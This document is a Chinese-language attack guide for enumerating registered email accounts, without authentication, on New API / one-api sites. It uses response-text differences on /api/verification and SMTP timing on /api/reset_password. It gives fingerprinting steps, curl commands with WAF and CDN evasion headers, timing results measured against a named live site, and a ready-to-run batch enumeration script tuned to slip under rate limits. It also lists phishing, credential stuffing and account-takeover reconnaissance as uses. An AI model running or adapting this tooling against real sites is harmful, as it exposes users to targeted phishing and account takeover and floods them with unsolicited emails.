# New API / one-api 未认证邮箱账号存在性 oracle

## 0. 适用与前置

- 目标为 New API（Calcium-Ion/new-api）或 one-api 系站点，通常 API 根即站点根，路径形如
  `GET /api/verification?email=`、`GET /api/reset_password?email=`。
- 指纹：`GET /api/status` 返回 `x-new-api-version` 头；响应里含 `turnstile_check`、`HeaderNavModules` 等字段。
- 需要目标开启邮箱验证功能且 SMTP 可用（否则信道 A 可能直接成功发信但文案不变，信道 B 两条都秒回）。
- 不需要任何账号、Cookie、Token。
- **必须 `--noproxy '*'`**：本机若挂了 HTTP 代理，会拿到代理注入页/403，结论全错。
- 带浏览器 UA（Chrome/131 之类）和 `Origin: https://<host>`，避免被 CDN/WAF 直接拦。

## 1. 信道 A：/api/verification 文案差异（首选，单发即可判定）

```bash
HOST=https://api.example.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 已注册邮箱
curl -sS --noproxy '*' -A "$UA" -H "Origin: $HOST" \
  -G --data-urlencode "email=<已知已注册邮箱>" "$HOST/api/verification"

# 不存在的邮箱（用随机串，别用真实域名的常见地址）
curl -sS --noproxy '*' -A "$UA" -H "Origin: $HOST" \
  -G --data-urlencode "email=nx$(date +%s)@example.com" "$HOST/api/verification"
```

判据（HTTP/2 200）：

| 情况 | 响应体 |
|---|---|
| 已注册 | `{"message":"Email address is already in use","success":false}` |
| 未注册 | `{"message":"","success":true}`（并会真的发一封验证邮件） |

注意：文案随版本/i18n 可能变化。**先做双向对照**（一个已知已注册 + 一个随机不存在），
不要只凭单条响应下结论。

## 2. 信道 B：/api/reset_password 同步 SMTP 时序

```bash
# 各打 2 次，间隔 ≥2.5s，记录 time_total
curl -sS --noproxy '*' -A "$UA" -H "Origin: $HOST" -o /dev/null \
  -w 'existing  %{http_code} %{size_download}B %{time_total}s\n' \
  -G --data-urlencode "email=<已知已注册邮箱>" "$HOST/api/reset_password"

curl -sS --noproxy '*' -A "$UA" -H "Origin: $HOST" -o /dev/null \
  -w 'nonexist  %{http_code} %{size_download}B %{time_total}s\n' \
  -G --data-urlencode "email=nx$(date +%s)@example.com" "$HOST/api/reset_password"
```

实测样本（api.ntapi.org）：

```
existing  200 29B 4.209350s
existing  200 29B 5.511128s
nonexist  200 29B 0.342247s
nonexist  200 29B 0.683564s
```

两次响应体**完全一致**（`{"message":"","success":true}`，29 字节），差异只体现在耗时：
已注册邮箱走同步 SMTP 发信（3.4–5.5s），不存在邮箱不查库/不发信直接返回（0.34–0.68s）。
建议每类采 2–3 个样本取中位数，并剔除网络抖动；同一模式下重复测量稳定才算成立。

## 3. 批量枚举脚本

```bash
#!/usr/bin/env bash
# 用法: bash newapi_email_enum_oracle.sh https://api.example.com emails.txt [间隔秒=16]
set -u
BASE="${1%/}"; LIST="${2:?emails.txt}"; SLEEP="${3:-16}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

while read -r email; do
  email="$(echo "$email" | tr -d '\r' | xargs)"
  [ -z "$email" ] && continue

  body=$(curl -sS --noproxy '*' --max-time 30 -A "$UA" -H "Origin: $BASE" \
         -G --data-urlencode "email=$email" "$BASE/api/verification" 2>/dev/null)

  t=$(curl -sS --noproxy '*' --max-time 60 -A "$UA" -H "Origin: $BASE" -o /dev/null \
         -w '%{time_total}' -G --data-urlencode "email=$email" "$BASE/api/reset_password" 2>/dev/null)

  case "$body" in
    *"already in use"*)   echo "EXISTS  $email  time=${t}s  body=$body" ;;
    *'"success":true'*)   echo "ABSENT  $email  time=${t}s  body=$body" ;;
    *)                    echo "UNKNOWN $email  time=${t}s  body=$body" ;;
  esac

  sleep "$SLEEP"
done < "$LIST"
```

限速：`/api/verification` 受 `EmailVerificationRateLimit`（2 次/30s）限制，建议 **≥16s/条**。
`/api/reset_password` 每次都会对已注册邮箱真发一封重置邮件，**别高频刷**，否则会触发邮件
服务商限额、也可能引起运营方告警。

## 4. 失败/误判的常见原因

- **走了本机代理**：拿到代理页或 403。务必 `--noproxy '*'`（python 里 `unset http_proxy https_proxy`）。
- **CDN 挑战**：Cloudflare 前置时缺 UA/Origin 会被 challenge，返回 HTML 而非 JSON。
- **开了 turnstile**：`/api/status` 里 `turnstile_check=true` 时 `/api/verification` 会要求令牌，
  信道 A 不可用；信道 B 仍可尝试。
- **SMTP 未配置**：`/api/reset_password` 对两类邮箱都秒回，信道 B 失效；仅用信道 A。
- **限流**：返回 429 或 `{"message":"...too many..."}`，需降速（≥16s）后重试，别把限流响应当成"不存在"。
- **邮箱大小写 / 别名**：服务端通常按原样入库，大小写不同可能被当不同账号，枚举前统一小写。
- 响应里 `message` 为空但 `success:true` **不能单独判定不存在**——它同时是成功发信的回执，
  必须与已知已注册样本对照。

## 5. 影响

未认证即可稳定判定任意邮箱是否注册，可用于：
- 定向钓鱼/话术定制（确认该公司确有该员工账号）；
- 凭据复用验证与撞库前置筛选（只在真实账号上尝试，降低噪声）；
- 结合弱口令/重置流程做账号接管的前置侦察。

低危：仅泄露账号存在性，不直接拿到数据或权限。
